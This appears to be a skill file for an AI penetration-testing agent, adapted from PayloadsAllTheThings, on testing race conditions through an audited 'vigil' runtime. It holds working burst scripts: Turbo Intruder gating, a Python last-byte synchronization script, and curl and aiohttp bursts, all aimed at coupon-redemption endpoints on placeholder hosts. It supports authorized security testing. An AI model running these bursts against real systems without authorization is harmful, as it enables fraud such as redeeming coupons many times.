---
description: HTTP/2 single-packet, HTTP/1.1 last-byte sync (Turbo-Intruder gating and a stdlib runtime script), audited in-runtime burst recipes
skill: race-condition-testing
source: PayloadsAllTheThings — Race Condition
source_revision: 3ac27901c711bdf3f5b65a7b1d1820a1f65bd09a
source_license: MIT; see THIRD_PARTY_NOTICES.md
---

# Race Condition Payloads

> Source: PayloadsAllTheThings — Race Condition

## HTTP/2 Single-Packet Attack

Send 20-30 requests simultaneously in a single TCP packet, ensuring they arrive at the server at the exact same time.

### Turbo Intruder (Burp Extension)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    # Queue all requests with a gate
    for i in range(30):
        engine.queue(target.req, gate='race1')

    # Release all at once
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### Runtime availability

Turbo Intruder is a Burp extension, and the runtime image ships no HTTP/2 single-packet library
(no h2spacex, no `h2`), so the single-packet attack does not run from `kali exec` as shipped. The
HTTP/1.1 last-byte technique does, from the stdlib script below. A lead that still needs
single-packet timing goes in `coverage_gaps` naming the technique, never as a negative.

## HTTP/1.1 Last-Byte Synchronization

For servers that don't support HTTP/2:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=1,
                           pipeline=False)

    for i in range(30):
        engine.queue(target.req, gate='race1')

    # This holds back the last byte of each request
    # then releases them all simultaneously
    engine.openGate('race1')
```

## Common Attack Scenarios

- [ ] Account creation with unique constraints (email, username)

## Running a burst through the audit pipeline

Target traffic goes through one `vigil assess kali exec` call; the parallelism lives inside the
runtime command, never as backgrounded host-side curls:

```bash
vigil assess kali exec --technique RACE-CONDITION --probe-kind payload --identity-env A=user_a \
  --intent "20-way redeem burst (wide window)" --phase consume-test --timeout 120 -- bash -c '
h=$(mktemp); trap "rm -f $h" EXIT   # a file of its own: lanes share the runtime
printf "%s\n" "$VIGIL_HEADERS_A" > "$h"   # every header the identity holds
seq 1 20 | xargs -P 20 -I{} curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  -H @"$h" -H "Content-Type: application/json" \
  -d "{\"code\":\"COUPON\"}" https://target.example/api/redeem | sort | uniq -c'
```

Write the headers to a `mktemp` file, never a fixed path: parallel lanes share the runtime
container, and another lane's identity written to the same file sends this burst as the wrong user.

Send `$VIGIL_HEADERS_A` whole, never only `$VIGIL_COOKIE_A`: the cookie projection drops the
identity's CSRF token and other stored headers, so a state-changing request is refused for that
reason and reads as an authorization denial.

A curl/xargs burst spreads requests over milliseconds; it finds wide windows only. A negative from
it is not conclusive: run the last-byte script below before closing the lead, and record
single-packet as a coverage gap when the window is narrower still.

Last-byte synchronization with the runtime's stdlib `python3` (run it as a probe script through
`vigil assess kali exec … --identity-env A=user_a -- python3 <script>`,
`agent/skills/write-probe-script/SKILL.md`): every connection sends its request minus the final
byte, then the final bytes go out back to back.

```python
import os, socket, ssl

HOST, PATH, N = "target.example", "/api/redeem", 20
body = b'{"code":"COUPON"}'
extra = os.environ.get("VIGIL_REQUIRED_HEADERS", "")  # program attribution headers, when declared
head = (f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\n"
        + "".join(f"{line}\r\n" for line in os.environ["VIGIL_HEADERS_A"].splitlines())
        + "".join(f"{line}\r\n" for line in extra.splitlines() if line)
        + f"Content-Type: application/json\r\nContent-Length: {len(body)}\r\n"
        "Connection: close\r\n\r\n")
req = head.encode() + body
ctx = ssl.create_default_context()
socks = [ctx.wrap_socket(socket.create_connection((HOST, 443)), server_hostname=HOST)
         for _ in range(N)]
for s in socks:
    s.sendall(req[:-1])
for s in socks:
    s.sendall(req[-1:])
for s in socks:
    print(s.recv(4096).split(b"\r\n", 1)[0].decode(errors="replace"))
```

Prepare N identical requests via curl config file (runtime curl, HTTP/2 multiplexing):

```bash
vigil assess kali exec --technique RACE-CONDITION --probe-kind payload --identity-env A=user_a \
  --intent "20-way HTTP/2 multiplexed redeem burst" --phase consume-test --timeout 120 -- bash -c '
h=$(mktemp); cfg=$(mktemp); trap "rm -f $h $cfg" EXIT
printf "%s\n" "$VIGIL_HEADERS_A" > "$h"
# Create config file with 20 parallel POST requests
for i in $(seq 1 20); do
  echo "url = https://target/redeem-coupon"
  echo "request = POST"
  echo "data = code=DISCOUNT50"
  echo "header = \"@$h\""
  echo "next"
done > "$cfg"

# Send all simultaneously via HTTP/2 multiplexing
curl --parallel --parallel-max 20 -K "$cfg" -o /dev/null -w "%{http_code}\n"'
```

Alternative: Python asyncio for precise timing (the runtime's `python3` has `aiohttp`; run it as a
probe script through `vigil assess kali exec … --identity-env A=user_a -- python3 <script>`,
`agent/skills/write-probe-script/SKILL.md`):

```python
import asyncio, aiohttp, os
headers = dict(line.split(": ", 1) for line in os.environ["VIGIL_HEADERS_A"].splitlines())
async def race():
    async with aiohttp.ClientSession(headers=headers) as s:
        tasks = [s.post('https://target/redeem-coupon', data={'code':'DISCOUNT50'}) for _ in range(20)]
        return await asyncio.gather(*tasks)
asyncio.run(race())
```
